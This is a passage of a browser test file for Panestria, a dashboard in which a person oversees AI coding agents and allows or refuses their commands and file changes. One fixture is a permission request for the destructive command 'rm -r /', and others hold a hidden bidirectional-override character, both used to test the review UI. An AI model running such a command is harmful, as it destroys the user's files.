    answer = 'lose'; await button(page,'Look again').click(); await expect(page.getByRole('alert')).toHaveText('Panestria did not answer. Look again in a moment.');
    answer = ''; s.changes[one.id] = [changed()]; await button(page,'Look again').click(); await expect(put).toBeVisible(); answer = 'lose'; await put.click(); await expect(page.getByRole('alert')).toHaveText('Panestria did not answer, so nobody knows whether this arrived. Look again: if it did, the branch is named here.'); answer = '';
    one.state = 'WORKING'; one.changed_at = new Date().toISOString(); await expect(page.getByText('This work went on after Panestria had looked')).toBeVisible({timeout:15000});
    await button(page,'Back to the conversation').click(); await expect(see).toHaveCount(0); await expect(button(page,'Stop')).toBeVisible(); await close();
  },
  async 'a late look changes only the work that it is about'() {
    const one = thread(), two = thread({title:'Two'}), [shut,go] = gate(), s = {threads:[one,two],files:{[one.id]:'HERE',[two.id]:'HERE'},changes:{[one.id]:[changed({path:'of-one'})],[two.id]:[changed({path:'of-two'})]}}, {page,close,show} = await open(s);
    s.hook = async ({path}) => {if(path.endsWith(`${one.id}/changes`)) await shut; return false;};
    await show('One'); await button(page,'See the changes').click(); await expect(page.getByText('looks through the files')).toBeVisible(); await show('Two'); await button(page,'See the changes').click(); await expect(page.getByText('of-two')).toBeVisible();
    go(); await sleep(300); await expect(page.getByText('of-one')).toHaveCount(0); await expect(page.getByText('of-two')).toBeVisible(); await close();
  },
  async 'one yes is sent once, and a new look begins empty'() {
    const one = thread(), s = {threads:[one],files:{[one.id]:'HERE'},changes:{[one.id]:[changed({path:'first-look'})]}}, {page,close,show} = await open(s); let [shut,go] = gate();
    s.hook = async ({path}) => {if(path.endsWith('changes')) await shut; return false;};
    await show('One'); await button(page,'See the changes').click(); go(); await expect(page.getByText('first-look')).toBeVisible(); [shut,go] = gate();
    await button(page,'Put it into my project').click(); await button(page,'One moment…').click({force:true}); await page.keyboard.press('Enter'); await sleep(200); assert.equal(s.taken.length,1); go(); await expect(page.getByText('This is in your project now')).toBeVisible(); assert.equal(s.taken.length,1);
    [shut,go] = gate(); await button(page,'Look again').click(); await expect(page.getByText('looks through the files')).toBeVisible(); const looks = s.looks.length; await button(page,'Look again').click({force:true}); await sleep(200); assert.equal(s.looks.length,looks); await expect(page.getByText('first-look')).toHaveCount(0); await expect(page.getByText('This is in your project now')).toHaveCount(0); go(); await expect(page.getByText('first-look')).toBeVisible();
    s.about = {[one.id]:{thread_id:'other'}}; await button(page,'Look again').click(); await expect(page.getByRole('alert')).toHaveText('Panestria did not answer. Look again in a moment.'); await expect(page.getByText('first-look')).toHaveCount(0); await close();
  },
  async 'there is nothing to see without files, and nothing on the phone'() {
    const gone = thread({title:'Gone',state:'CLOSED',can_start:true}), fresh = thread({title:'Fresh',started:false,state:'CLOSED',can_start:true}), threads = [gone,fresh], files = {[gone.id]:'GONE',[fresh.id]:'HERE'};
    const {page,close,show} = await open({threads,files}); for(const title of ['Gone','Fresh']) {await show(title); await sleep(200); await expect(button(page,'See the changes')).toHaveCount(0);} await close();
    const one = thread(), small = await open({threads:[one],files:{[one.id]:'HERE'}},onPhone); await small.page.locator('.row').first().click(); await sleep(300); await expect(button(small.page,'See the changes')).toHaveCount(0); await small.close();
  },
  async 'very old work without a project does not claim that its files were deleted'() {
    const one = thread({folder:null,state:'CLOSED',can_start:true}), {page,close,show} = await open({threads:[one],files:{[one.id]:'PART'}}); await show('One');
    await expect(page.getByText('This work is from before work had a project, so it cannot go on.')).toBeVisible(); await expect(page.getByText('were deleted')).toHaveCount(0); await expect(page.getByLabel('Write to Codex')).toBeDisabled(); await close();
  },
  async 'work can be stopped while it waits for an answer'() {
    const [one,asked] = waitsFor('One'), s = {threads:[one],waiting:[asked]}, {page,close,show} = await open(s); await show('One'); await page.getByRole('button',{name:'Stop this work'}).click(); await expect.poll(()=>s.orders.map(({kind})=>kind)).toEqual(['INTERRUPT']); assert.deepEqual(s.decisions,[]); await close();
  },
  // ---- 9: Enter ----
  async 'Enter sends once, also when it is held, and not while a letter is chosen'() {
    const s = {threads:[thread()]}, {page,close,show,field} = await open(s); await show('One'); await field.fill('Hello');
    await field.evaluate(element=>element.dispatchEvent(new KeyboardEvent('keydown',{key:'Enter',isComposing:true,bubbles:true,cancelable:true}))); await sleep(100); assert.equal(s.orders.length,0);
    await field.focus(); await page.keyboard.down('Enter'); for(let i=0;i<4;i++) {await field.evaluate(element=>{if(!element.value) {Object.getOwnPropertyDescriptor(HTMLTextAreaElement.prototype,'value').set.call(element,'again'); element.dispatchEvent(new Event('input',{bubbles:true}));}}); await page.keyboard.down('Enter');} await page.keyboard.up('Enter');
    await sleep(300); assert.deepEqual(s.orders.map(({text})=>text),['Hello']); await expect(field).toHaveValue('again'); await expect(field).toBeFocused(); await close();
  },
  async 'a question does not take the page from words that are being written'() {
    const one = thread({state:'WORKING'}), asked = wish(one,{command:'make'}), s = {threads:[one]}, {page,close,show,field,allow,title,home} = await open(s); await show('One'); await field.pressSequentially('Please');
    Object.assign(one,{state:'NEEDS_YOU',waiting_requests:1}); s.waiting = [asked]; await expect(page.getByText('Codex waits for your permission.').first()).toBeVisible(); await expect(field).toBeFocused(); await field.pressSequentially(' go on'); await expect(field).toHaveValue('Please go on'); await expect(allow).toHaveCount(0);
    await home(); await show('One'); await expect(field).toHaveValue('Please go on'); await sleep(200); await expect(allow).toHaveCount(0);  // Also when they come back to it.
    await page.getByRole('button',{name:'Look at it'}).click(); await expect(title).toHaveText('May Codex run this command?'); await expect(title).toBeFocused(); await ready(allow); await allow.click(); await expect(field).toHaveValue('Please go on'); await close();
  },
  async 'the old sign for a letter that is still chosen counts, too'() {
    const s = {threads:[thread()]}, {close,show,field} = await open(s); await show('One'); await field.fill('Hello'); await field.evaluate(element=>element.dispatchEvent(new KeyboardEvent('keydown',{key:'Enter',keyCode:229,bubbles:true,cancelable:true}))); await sleep(200); assert.equal(s.orders.length,0); await expect(field).toHaveValue('Hello'); await close();
  },
  async 'letters are not lost when a question comes or goes'() {
    // The owner has just sent something, and goes on writing.
    const [one,asked] = waitsFor('One'), s = {threads:[one,thread({title:'Two'})]}, {page,close,show,field,instead,allow,title,home} = await open(s); one.state = 'WORKING'; one.waiting_requests = 0; await show('One'); await field.pressSequentially('First'); await field.press('Enter');
    Object.assign(one,{state:'NEEDS_YOU',waiting_requests:1}); s.waiting = [asked]; await expect(page.locator('.banner')).toContainText('Codex waits for your permission.'); await expect(field).toBeFocused(); await page.keyboard.type('Second'); await expect(field).toHaveValue('Second'); await field.press('Enter'); await sleep(200); await expect(allow).toHaveCount(0); await expect.poll(()=>s.orders.map(({text})=>text)).toEqual(['First','Second']);
    // The question is over while the owner writes about it. An answer before that does not change where the letters go.
    await button(page,'Look at it').click(); await instead.pressSequentially('No, ue the'); for(let i=0;i<5;i++) await page.keyboard.press('ArrowLeft'); s.waiting = []; Object.assign(one,{state:'WORKING',waiting_requests:0}); await expect(field).toBeFocused(); await page.keyboard.type('s'); await expect(field).toHaveValue('No, use the'); assert.equal(s.decisions.length,0); await field.fill('');
    // Without anything written for a while, a question takes the page by itself.
    await sleep(5200); s.waiting = [wish(one)]; Object.assign(one,{state:'NEEDS_YOU',waiting_requests:1}); await expect(allow).toBeVisible(); await expect(title).toBeFocused(); await home(); await close();
  },
  // ---- 10: without eyes, without a mouse ----
  async 'each question of the same work is announced, and a row keeps the focus when it moves'() {
    const one = working(), s = {threads:[one]}, {page,close,row} = await open(s), said = page.locator('.app > .quiet'); await row('One').focus();
    await said.evaluate(element=>{window.heard = 0; new MutationObserver(found=>{window.heard += found.some(({addedNodes})=>addedNodes.length) ? 1 : 0;}).observe(element,{childList:true,subtree:true,characterData:true});});
    for(let i=1;i<=3;i++) {s.waiting = [wish(one)]; Object.assign(one,{state:'NEEDS_YOU',waiting_requests:1}); await expect.poll(()=>page.evaluate(()=>window.heard),{timeout:5000}).toBe(i); await expect(page.locator('.queue .row')).toBeFocused();}
    s.waiting = []; Object.assign(one,{state:'WORKING',waiting_requests:0}); await expect(page.locator('.projects .row')).toBeFocused(); await close();
  },
  async 'a new question is announced once, and the keyboard keeps its place'() {
    const one = thread({title:'One',state:'WORKING'}), s = {threads:[one,thread({title:'Two'})]}, {page,close,row,refuse,title,fresh} = await open(s), said = page.locator('.app > .quiet');
    Object.assign(one,{state:'NEEDS_YOU',waiting_requests:1}); s.waiting = [wish(one)]; await expect(said).toHaveText('Codex waits for your permission: One'); await expect(page).toHaveTitle('(1) Panestria');
    await row('One').focus(); await page.keyboard.press('ArrowDown'); await expect(row('Two')).toBeFocused(); await page.keyboard.press('ArrowUp'); await page.keyboard.press('Enter'); await expect(title).toBeFocused(); await expect(title).toHaveText('May Codex run this command?');
    await ready(refuse); await refuse.focus(); await page.keyboard.press('Enter'); await expect(refuse).toHaveCount(0); await expect(title).toHaveText('One'); await expect(page).toHaveTitle('Panestria'); await expect(page.locator('.banner button')).toBeFocused(); await page.keyboard.press('Enter'); await expect(fresh).toBeFocused();
    await page.keyboard.press('ArrowUp'); await expect(row('Two')).toBeFocused(); await page.keyboard.press('Enter'); await expect(title).toBeFocused(); await page.keyboard.press('Escape'); await expect(fresh).toBeFocused(); await close();
  },
  async 'on a narrow window, one thing is shown at a time'() {
    const s = {threads:Array.from({length:60},(_,i)=>thread({title:'Work '+i}))}, {page,close,row,title,fresh} = await open(s,{width:360,height:740}); await row('Work 5').first().click(); await expect(title).toBeInViewport(); await expect(title).toBeFocused();
    assert.equal(await page.evaluate(()=>document.documentElement.scrollWidth),360); await page.getByRole('button',{name:'‹ All work'}).click(); await expect(page.getByRole('heading',{name:'Nothing needs you'})).toBeInViewport(); await expect(fresh).toBeInViewport(); await expect(fresh).not.toBeFocused(); await close();
  },
  // ---- All agents and projects together, and going from one to the next ----
  async 'the start page has every project, every agent, and what each said last'() {
    const [ask,first] = waitsFor('Reminders',{folder:'/home/me/shop'},{command:'make test\u202e'}), work = thread({title:'Faster list',state:'WORKING'}), done = thread({title:'Tax',agent:'claude-code',folder:'/home/me/site'}), old = thread({title:'Old notes',state:'CLOSED',can_start:true}), lost = thread({title:'Libraries',state:'UNKNOWN',folder:'/home/me/site'});
    const s = {threads:[work,ask,done,old,lost],waiting:[first],said:{[work.id]:'I test it now.\u202e',[done.id]:'All tests pass.'}}, {page,close,row,fresh} = await open(s), part = name => page.getByRole('region',{name:`Project ${name}`}), names = () => page.locator('.projects h2').allInnerTexts();
    await expect(page.getByRole('heading',{name:'1 thing needs you'})).toBeVisible(); await expect(page.getByText('1 is being worked on. 1 is finished. 1 stopped early.')).toBeVisible();
    await expect(page.locator('.queue .row')).toContainText('shop: Codex wants to run a command. 30 min left'); await expect(page.locator('.queue code')).toHaveText('make test\u27e8U+202E\u27e9'); await expect(part('shop')).toContainText('1 needs you'); await expect(part('shop').locator('.row')).toHaveCount(0);
    await expect(part('ledger').locator('.row')).toHaveCount(1); await expect(part('ledger').locator('q')).toHaveText('I test it now.\u27e8U+202E\u27e9'); await expect(part('site')).toContainText('Claude Code has finished, just now'); await expect(part('site')).toContainText('Contact with Codex was lost, so it may not be finished');
    assert.deepEqual(await names(),['ledger','shop\n1 needs you','site']); s.waiting = [wish(done,files(file({path:'a.ts'}),file({path:'b.ts'})))]; Object.assign(done,{state:'NEEDS_YOU',waiting_requests:1}); await expect(page.locator('.queue .row')).toContainText('site: Claude Code wants to change 2 files'); await expect(page.locator('.queue code')).toHaveText('a.ts, b.ts'); assert.deepEqual(await names(),['ledger','shop','site\n1 needs you']);
    await expect(row('Old notes')).toHaveCount(0); await page.getByRole('button',{name:'Show earlier work (1)'}).click(); await expect(row('Old notes')).toContainText('Closed'); await expect(fresh).toBeInViewport(); await close();
  },
  async 'a change shows its size and its signs, and a new file has no signs'() {
    const [one,asked] = waitsFor('One',{},files(file({path:'a.ts',diff:' a\n-b\n+c\n+d\u202e\n'}),file({path:'b.ts',change:'add',diff:'-x\n+y'}))), s = {threads:[one],waiting:[asked]}, {page,close,show} = await open(s), pre = at => page.locator('.part pre').nth(at); await show('One');
    await expect(page.getByRole('heading',{name:'Change, 4 lines'})).toBeVisible(); await expect(page.getByRole('heading',{name:'New file, 2 lines'})).toBeVisible(); assert.equal(await pre(0).evaluate(({textContent})=>textContent),' a\n-b\n+c\n+d\u27e8U+202E\u27e9\n');
    assert.deepEqual(await pre(0).locator('span').evaluateAll(found=>found.map(({dataset})=>dataset.sign)),['','-','+','+']); await expect(pre(1).locator('[data-sign]')).toHaveCount(0); await expect(page.getByText('Careful: this has characters')).toBeVisible(); await close();
  },
  async 'what is quiet stands out, and what the owner has seen steps back'() {
    const past = minutes => new Date(Date.now()-minutes*60000).toISOString(), quiet = thread({title:'Quiet',state:'WORKING',changed_at:past(14)}), busy = thread({title:'Busy',state:'WORKING',changed_at:past(3)}), done = thread({title:'Tax',events:2,changed_at:past(9)});
    const s = {threads:[quiet,busy,done],entries:{[done.id]:[told(1,'Go','DONE'),said(2,'All tests pass.')],[quiet.id]:[said(1,'I look.')]},said:{[done.id]:'All tests pass.',[quiet.id]:'I look.'}}, {page,close,row,home,show} = await open(s);
    await expect(row('Quiet')).toContainText('Codex is working, but nothing new for 14 min'); await expect(row('Quiet')).toHaveAttribute('data-quiet','true'); await expect(row('Busy')).toHaveAttribute('data-quiet','false'); await expect(row('Busy').locator('small')).toHaveText('Codex is working'); await expect(row('Tax').locator('q')).toHaveText('All tests pass.'); await expect(row('Tax')).toHaveAttribute('data-news','true');
    await show('Tax'); await expect(page.locator('[data-seq="2"]')).toBeVisible(); await expect(row('Busy').locator('small')).toHaveText('Codex'); await expect(row('Quiet').locator('small')).toContainText('nothing new for 14 min'); await home(); await expect(row('Tax').locator('q')).toHaveCount(0); await expect(row('Tax')).toContainText('Codex has finished, 9 min ago');
    await show('Quiet'); await expect(page.locator('[data-seq="1"]')).toBeVisible(); await home(); await expect(row('Quiet').locator('q')).toHaveText('I look.'); await expect(row('Quiet')).toHaveAccessibleName(/14 min It says: I look\.$/); done.events = 3; await expect(row('Tax').locator('q')).toHaveText('All tests pass.'); await close();
  },
  async 'after an answer the next question is one key away'() {
    const [one,first] = waitsFor('One',{},{command:'ls'}), [two,second] = waitsFor('Two',{},{command:'rm -r /'}), s = {threads:[one,two],waiting:[first,second]}, {page,close,show,allow,title} = await open(s); await show('One'); await ready(allow);
    await page.keyboard.press('Control+Enter'); const next = page.getByRole('button',{name:'Next: Two'}); await expect(next).toBeFocused(); await page.keyboard.press('Enter'); await expect(page.locator('.part pre')).toHaveText('rm -r /'); await expect(title).toBeFocused();
    await page.keyboard.press('Control+Enter'); await sleep(200); assert.equal(s.decisions.length,1); await ready(allow); await page.keyboard.press('Control+Enter'); await expect(page.getByText('Allowed. Nothing else needs you.')).toBeVisible(); assert.deepEqual(s.decisions.map(([id])=>id),[first.id,second.id]);
    await show('One'); await expect(page.locator('.banner')).toHaveCount(0); await show('Two'); await expect(page.locator('.banner')).toHaveCount(0); await close();
  },
  async 'a no can say what should happen instead'() {
    const [one,first] = waitsFor('One'), [two,second] = waitsFor('Two',{agent:'cursor',can_add:false}), s = {threads:[one,two],waiting:[first,second]}, {page,close,show,instead} = await open(s); let fail = true;
    s.hook = async({path,route})=>{if(fail && path.endsWith('/decision')) {fail = false; await route.abort(); return true;}};
    await show('One'); await instead.fill('Use the test copy'); await sleep(1100); await instead.press('Enter'); await expect(page.getByRole('alert')).toContainText('nobody knows whether this arrived'); await expect(instead).toHaveValue('Use the test copy'); assert.equal(s.orders.length,0);
    await page.getByRole('button',{name:"Don't allow, and send"}).click(); await expect.poll(()=>s.orders.map(({kind,text})=>[kind,text])).toEqual([['STEER','Use the test copy']]); assert.deepEqual(s.decisions.map(([,allow])=>allow),[false,false]);
    await expect(page.getByText('Not allowed. The AI is told.')).toBeVisible(); await expect(page.locator('.talk textarea')).toHaveValue(''); await expect(page.locator('.yours')).toHaveCount(1);
    await show('Two'); await expect(page.getByText('you can write to it when it has finished')).toBeVisible(); await expect(instead).toHaveCount(0); await close();
  },
  async 'words for one question do not refuse the next one'() {
    const [one,first] = waitsFor('One'), second = wish(one,{command:'make b'}), s = {threads:[one],waiting:[first,second]}, {page,close,show,instead} = await open(s); await show('One'); await instead.fill('Not this'); await sleep(1100);
    // Whoever has just written may go on writing. So the next question waits until they open it.
    await page.keyboard.press('Enter'); await expect.poll(()=>s.decisions.length).toBe(1); await expect(page.locator('.talk .bar textarea')).toBeFocused(); await page.getByRole('button',{name:'Look at it'}).click();
    await expect(page.locator('.part pre')).toHaveText('make b'); await instead.fill('x'); await page.keyboard.press('Enter'); await sleep(200); assert.equal(s.decisions.length,1); await expect(instead).toHaveValue('x'); await close();
  },
  async 'whoever comes back sees where the new part begins'() {
    const one = thread({state:'WORKING'}), list = Array.from({length:30},(_,i)=>said(i+1,'m'+(i+1))), s = {threads:[one,thread({title:'Two'})],entries:{[one.id]:list}}, {page,close,show,home} = await open(s), mark = page.getByText('New since you last looked');
    await show('One'); await expect(page.locator('[data-seq="30"]')).toBeInViewport(); await expect(mark).toHaveCount(0); list.push(did(31,'COMMAND',{text:'a',exit_code:0})); await expect(page.getByText('Codex ran 1 command')).toBeVisible(); await expect(mark).toHaveCount(0); await home();
    list.push(did(32,'COMMAND',{text:'b',exit_code:0})); for(let i=33;i<=70;i++) list.push(said(i,'m'+i)); await show('One'); await expect(mark).toBeInViewport(); await expect(page.locator('[data-seq="70"]')).not.toBeInViewport(); await expect(page.getByText('Codex ran 1 command')).toHaveCount(2);
    await home(); await show('One'); await expect(page.locator('[data-seq="70"]')).toBeInViewport(); await expect(mark).toHaveCount(0); await close();
  },
  async 'when every place is taken, the page offers to close what is finished'() {
    const done = thread({title:'Finished work',changed_at:new Date(Date.now()-9e6).toISOString()}), newer = thread({title:'Newer'}), s = {threads:[newer,done,...Array.from({length:4},(_,i)=>thread({title:'W'+i,state:'WORKING'}))]}, {page,close,fresh} = await open(s), go = page.getByRole('button',{name:'Start',exact:true});
    await fresh.fill('One more'); await expect(go).toBeDisabled(); await fresh.press('Enter'); await sleep(200); assert.equal(s.begun.length,0); await page.getByRole('button',{name:'Close “Finished work” to make room'}).click();
    await expect(go).toBeEnabled(); assert.deepEqual(s.orders.map(({thread,kind})=>[thread,kind]),[[done.id,'CLOSE']]); await fresh.press('Enter'); await expect.poll(()=>s.begun.length).toBe(1); await close();
  },
  async 'room is made only of what is finished, also when it was begun here'() {
    const s = {agents:[{agent:'codex',reason:''}],threads:[]}, {page,close,fresh,row,show,home,field} = await open(s), room = page.getByRole('button',{name:'to make room'}); await fresh.fill('Work 0'); await page.getByLabel('Folder of your project').fill('~/ledger'); await fresh.press('Enter');
    for(let i=1;i<6;i++) {await fresh.fill('Work '+i); await fresh.press('Enter');} await expect.poll(()=>s.orders.length).toBe(6); await expect(page.getByText('Wait until something has finished.')).toBeVisible(); await expect(room).toHaveCount(0);
    const at = i => s.threads.find(({title})=>title==='Work '+i), past = i => new Date(Date.now()-(9-i)*6e4).toISOString(); for(const i of [0,1]) Object.assign(at(i),{state:'IDLE',changed_at:past(i)}); await expect(room).toHaveText('Close “Work 0” to make room',{timeout:9000});
    // Not where words of the owner are begun, or were not sent.
    await show('Work 0'); await field.fill('Half a'); await home(); await expect(room).toHaveText('Close “Work 1” to make room'); s.hook = async({path,refuse})=>{if(path.endsWith('/orders')) {await refuse('limit','The limit is reached.'); return true;}};
    await show('Work 1'); await field.fill('More'); await field.press('Enter'); await expect(page.locator('.failed')).toBeVisible(); await home(); await expect(row('Work 1')).toContainText('was not sent'); await expect(room).toHaveCount(0); await expect(page.getByText('Wait until something has finished.')).toBeVisible();
    // If it cannot be closed, the page says so.
    s.hook = undefined; await show('Work 0'); await field.fill(''); await home(); s.hook = async({path,refuse})=>{if(path.endsWith('/orders')) {await refuse('limit','It cannot be closed now.'); return true;}}; await room.click(); await expect(page.getByRole('alert')).toContainText('It cannot be closed now.'); await close();
  },
  async 'an answer that did not count says so, also when the question is gone'() {
    const [one,asked] = waitsFor('One'), s = {threads:[one,thread({title:'Two'})],waiting:[asked],hook:async({path,refuse})=>{if(path.endsWith('/decision')) {s.waiting = []; Object.assign(one,{state:'WORKING',waiting_requests:0}); await refuse('request_not_waiting','This request does not wait any more.'); return true;}}};
    const {page,close,show,refuse,row,home} = await open(s); await show('One'); await ready(refuse); await refuse.click(); await expect(page.locator('.banner')).toContainText('Your “no” to an earlier question did not count. This request does not wait any more.'); await sleep(2300); await expect(page.locator('.banner')).toBeVisible();
    await home(); await expect(row('One')).toContainText('Your answer did not count'); await expect(page.getByRole('heading',{name:'1 thing needs you'})).toBeVisible(); await show('One'); await button(page,'OK').click(); await expect(page.locator('.banner')).toHaveCount(0); await home(); await expect(row('One')).toContainText('Codex is working');
    const [other,wants] = waitsFor('One'), t = {threads:[other],waiting:[wants],hook:async({path,route})=>{if(path.endsWith('/decision')) {t.waiting = []; Object.assign(other,{state:'WORKING',waiting_requests:0}); await route.abort(); return true;}}}, next = await open(t);
    await next.show('One'); await ready(next.allow); await next.allow.click(); await expect(next.page.locator('.banner')).toContainText('Nobody knows whether your “yes” to an earlier question counted.'); await next.home(); await expect(next.row('One')).toContainText('Your answer may not have counted'); await next.close(); await close();
  },
  async 'an answer that did not count is told also when the same work asks again'() {
    const [one,first] = waitsFor('One',{},{command:'ls'}), second = wish(one,{command:'make deploy'}), s = {threads:[one],waiting:[first],hook:async({path,refuse})=>{if(path.endsWith('/decision') && path.includes(first.id)) {s.waiting = [second]; await refuse('request_not_waiting','It does not wait any more.'); return true;}}};
    const {page,close,show,allow,refuse,row,home,enter} = await open(s), told = page.locator('.banner.bad'); await show('One'); await ready(refuse); await refuse.click();
    await expect(page.locator('.part pre')).toHaveText('make deploy'); await expect(told).toContainText('Your “no” to an earlier question did not count. It does not wait any more.'); await home(); await expect(row('One')).toContainText('Your answer did not count. Codex wants to run a command. 30 min left'); await expect(row('One').locator('code')).toHaveText('make deploy');
    // The next answer does not take it away, nor does the end of the session.
    await show('One'); await expect(told).toBeVisible(); await ready(allow); await allow.click(); await expect(page.locator('.talk')).toBeVisible(); await expect(told).toBeVisible(); await expect(page.getByText('Nothing else needs you')).toHaveCount(0);
    s.session = false; await expect(page.getByText('Your session has ended.')).toBeVisible({timeout:9000}); await enter(); await expect(told).toBeVisible(); await button(page,'OK').click(); await expect(told).toHaveCount(0); await home(); await expect(row('One')).toContainText('Codex is working'); await close();
  },
  async 'the next answer is confirmed also beside a notice, and OK takes away only the notice of this work'() {
    const [one,first] = waitsFor('One',{},{command:'ls'}), second = wish(one,{command:'make deploy'}), [two,other] = waitsFor('Two',{},{command:'df'}), s = {threads:[one,two],waiting:[first,other]}, late = [first.id,other.id];
    s.hook = async({path,refuse})=>{if(!late.some(id=>path.endsWith(id+'/decision'))) return; if(path.includes(first.id)) s.waiting = [second,other]; else {s.waiting = s.waiting.filter(({id})=>id!==other.id); Object.assign(two,{state:'WORKING',waiting_requests:0});} await refuse('request_not_waiting','Too late.'); return true;};
    const {page,close,show,allow,refuse,home,row} = await open(s), told = page.locator('.banner.bad'); await show('One'); await ready(refuse); await refuse.click(); await expect(page.locator('.part pre')).toHaveText('make deploy'); await expect(told).toBeVisible();
    await ready(allow); await allow.click(); await expect(page.getByText('Allowed.')).toBeVisible(); await expect(told).toBeVisible(); await expect(button(page,'Next: Two')).toBeFocused(); await page.keyboard.press('Enter'); await ready(refuse); await refuse.click(); await expect(told).toBeVisible(); await button(page,'OK').click(); await expect(told).toHaveCount(0);
    await home(); await expect(row('One')).toContainText('Your answer did not count'); await expect(row('Two')).not.toContainText('Your answer');
    // Also above a question, and together with a message that failed.
    const third = wish(one,{command:'du'}); s.waiting = [third]; Object.assign(one,{state:'NEEDS_YOU',waiting_requests:1}); await show('One'); await expect(page.locator('.part pre')).toHaveText('du',{timeout:9000}); await expect(told).toBeVisible(); await button(page,'OK').click(); await expect(told).toHaveCount(0); await expect(page.locator('.part pre')).toHaveText('du'); await close();
  },
  async 'a row names a message that failed and an answer that did not count'() {
    const [one,asked] = waitsFor('One',{},{command:'ls'}), s = {threads:[one],waiting:[asked]}, {page,close,show,refuse,field,home,row} = await open(s); s.hook = async({path,refuse})=>{if(path.endsWith('/decision')) {s.waiting = []; Object.assign(one,{state:'WORKING',waiting_requests:0});} else if(!path.endsWith('/orders')) return; await refuse('limit','Too late.'); return true;};
    await show('One'); await ready(refuse); await refuse.click(); await expect(field).toBeVisible({timeout:9000}); await field.fill('More'); await field.press('Enter'); await expect(page.locator('.failed')).toBeVisible(); await home(); await expect(row('One')).toContainText('Your message was not sent. Your answer did not count'); await close();
  },
  async 'an answer that the end of the session cut off is not forgotten'() {
    // The no arrived, but its reply says that the session is over. Its words are neither sent nor lost.
    for(const over of [true,false]) {
      const [one,asked] = waitsFor('One'), s = {threads:[one],waiting:[asked],hook:async({path,refuse})=>{if(path.endsWith('/decision')) {if(over) {s.waiting = []; Object.assign(one,{state:'WORKING',waiting_requests:0});} s.session = false; await refuse('unauthorized','unauthorized',401); return true;}}}, {page,close,show,instead,enter,field} = await open(s);
      await show('One'); await instead.fill('Use the copy'); await sleep(1100); await instead.press('Enter'); await expect(page.getByText('Your session has ended.')).toBeVisible(); s.hook = undefined; await enter(); await expect(over ? field : instead).toHaveValue('Use the copy');
      await expect(over ? page.locator('.banner.bad') : page.locator('.bar [role=alert]')).toContainText(over ? 'Nobody knows whether your “no” to an earlier question counted.' : 'Your session ended before Panestria confirmed your answer.'); await sleep(300); assert.deepEqual(s.orders,[]); await close();
    }
  },
  async 'an old history does not bring back a question that is answered'() {
    // The history is late, so it still has the question when the overview has none.
    const [closed,release] = gate(); const [one,asked] = waitsFor('One'), entry = Object.assign(did(1,'REQUEST'),{request_id:asked.id,request_state:'WAITING'}); let hold = false;
    const s = {threads:[one],waiting:[asked],entries:{[one.id]:[entry]},hook:async({path})=>{if(hold && path.endsWith(one.id)) await closed;}}, {page,close,show,allow} = await open(s); await show('One'); await ready(allow); await expect(page.getByText('What Codex did before')).toBeVisible();
    hold = true; await allow.click(); await expect(page.locator('.banner')).toContainText('Allowed.'); for(let i=0;i<30;i++) {await sleep(100); assert.equal(await allow.count(),0,'The question came back.');}
    entry.request_state = 'ALLOWED'; release(); await expect(page.getByText('You allowed it.')).toBeVisible(); await close();
  },
  async 'a history that was asked before the answer and comes after it does not bring the question back'() {
    const [closed,release] = gate(), [one,asked] = waitsFor('One'), entry = Object.assign(did(1,'REQUEST'),{request_id:asked.id,request_state:'WAITING'}), s = {threads:[one],waiting:[asked],entries:{[one.id]:[entry]}}; let hold = false, held = false;
    s.hook = async({path,reply})=>{if(hold && !held && path.endsWith(one.id)) {held = true; const old = structuredClone({...s.about,thread:one,entries:[entry],before:null,waiting_orders:[]}); await closed; await reply(old); return true;}};
    const {page,close,show,allow} = await open(s); await show('One'); await ready(allow); s.about = await page.evaluate(async()=>{const {owner_id,project_id} = await (await fetch('/v1/agents')).json(); return {owner_id,project_id};});
    // Answered in another tab: this page has no answer of its own that would hold it back.
    hold = true; await expect.poll(()=>held,{timeout:9000}).toBe(true); s.waiting = []; Object.assign(one,{state:'WORKING',waiting_requests:0}); await expect(allow).toHaveCount(0,{timeout:9000}); await sleep(2300); entry.request_state = 'ALLOWED'; release();
    for(let i=0;i<30;i++) {await sleep(30); assert.equal(await allow.count(),0,'The question came back.');} await close();
  },
  async 'while the overview fails, a question that the history knows is shown'() {
    const one = working({title:'One'}), s = {threads:[one]}; let broken = false; s.hook = async({path,route})=>{if(broken && path==='/v1/agents') {await route.abort(); return true;}}; const {close,show,allow} = await open(s); await show('One'); await sleep(500); broken = true; await sleep(2500);
    const asked = wish(one); s.entries[one.id] = [Object.assign(did(1,'REQUEST'),{request_id:asked.id,request_state:'WAITING'})]; s.waiting = [asked]; Object.assign(one,{state:'NEEDS_YOU',waiting_requests:1}); await expect(allow).toBeVisible({timeout:15000}); await close();
  },
  async 'questions that are too many for the list keep their answers and their words'() {
    const asks = (seq, {id}) => Object.assign(did(seq,'REQUEST'),{request_id:id,request_state:'WAITING'});
    // An answered question does not come back while another one waits and the history is slow.
    const [one,first] = waitsFor('One',{waiting_requests:2},{command:'first'}), second = wish(one,{command:'second'}), entries = [asks(1,first),asks(2,second)], s = {threads:[one],known:[first,second],more_waiting:true,entries:{[one.id]:entries}};
    s.hook = async({path,reply})=>{if(path.endsWith('/decision')) {one.waiting_requests = 1; await reply(one); return true;}};
    const {page,close,show,allow} = await open(s), text = page.locator('.question .part pre'); await show('One'); await expect(text).toHaveText('first'); await ready(allow); await allow.click(); await expect(text).toHaveText('second'); for(let i=0;i<100;i++) {await sleep(50); assert.equal((await text.innerText()).trim(),'second');} entries[0].request_state = 'ALLOWED'; await sleep(2300); await expect(text).toHaveText('second'); await close();
    // An answer that failed is told at its question, not as one to an earlier question.
    const [two,wants] = waitsFor('Two'), t = {threads:[two],known:[wants],more_waiting:true,entries:{[two.id]:[asks(1,wants)]},hook:async({path,refuse})=>{if(path.endsWith('/decision')) {await refuse('thread_policy_changed','Your settings changed.'); return true;}}}, next = await open(t), told = next.page.locator('.banner.bad');
    await next.show('Two'); await ready(next.refuse); await next.refuse.click(); await expect(next.page.locator('.bar [role=alert]')).toContainText('Your settings changed.'); await sleep(2500); await expect(next.page.locator('.bar [role=alert]')).toBeVisible(); await expect(told).toHaveCount(0);
    // Its words come back with it after a new login. When it is gone, the owner is told.
    await next.instead.fill('Use the copy'); t.session = false; await expect(next.page.getByText('Your session has ended.')).toBeVisible({timeout:9000}); await next.enter(); await expect(next.instead).toHaveValue('Use the copy',{timeout:9000});
    t.entries[two.id][0].request_state = 'EXPIRED'; Object.assign(two,{state:'WORKING',waiting_requests:0}); await expect(told).toContainText('Your “no” to an earlier question did not count.',{timeout:9000}); await next.close();
  },
  async 'an answer that did not count is told, although an old history still shows its question'() {
